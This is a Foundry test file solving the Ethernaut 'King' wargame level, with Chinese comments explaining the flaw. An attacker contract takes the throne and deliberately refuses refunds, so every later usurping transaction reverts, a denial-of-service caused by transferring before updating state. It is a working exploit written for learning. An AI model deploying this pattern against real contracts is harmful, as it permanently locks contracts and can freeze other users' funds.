// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {KingFactory} from "../src/levels/KingFactory.sol";
import {King} from "../src/levels/King.sol";

// 攻击合约：故意不写 receive/fallback —— 成为国王后拒绝一切退款
contract KingAttacker {
    King public target;

    constructor(King _target) payable {
        target = _target;
    }

    function claim() public payable {
        // 上位：转 ≥ prize 给 King，触发 receive → king = 本合约
        (bool ok, ) = address(target).call{value: msg.value}("");
        require(ok, "claim failed");
    }
    // 注意：这里没有 receive()/fallback() —— 这正是武器
}

// Level 9: King
// 成为国王后拒绝收钱 → 官方夺位时 transfer 给老国王失败 → 夺位交易整体回滚
// DoS 家族：外部转账失败拖死状态更新（又是"先转账后改状态"的顺序问题）
contract Level09_King_Test is Test {
    address public player = makeAddr("player");
    KingFactory public factory;
    King public instance;

    function setUp() public {
        factory = new KingFactory();
        instance = King(payable(factory.createInstance{value: 0.001 ether}(player)));
        assertEq(instance._king(), address(factory), "factory should start as king");
    }

    function test_Solve() public {
        // ① 部署攻击合约并带上 prize 的钱
        KingAttacker attacker = new KingAttacker{value: 0.001 ether}(instance);

        // ② 上位：转 0.001 ether（≥ prize）→ 老国王（工厂）收钱 → 攻击合约当国王
        attacker.claim{value: 0.001 ether}();
        assertEq(instance._king(), address(attacker), "attacker should be king");

        // ③ 官方夺位：转账给老国王（攻击合约）→ 攻击合约拒绝收钱 → 整个夺位交易回滚
        // 注意：expectRevert 捕获回滚后，低层 call 的返回值无意义，不能断言它
        address usurper = makeAddr("usurper");
        vm.deal(usurper, 1 ether);
        vm.prank(usurper);
        vm.expectRevert();
        address(instance).call{value: 0.001 ether}("");

        // 王位永固
        assertEq(instance._king(), address(attacker), "kingship lost");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 9 not cleared"
        );
    }
}
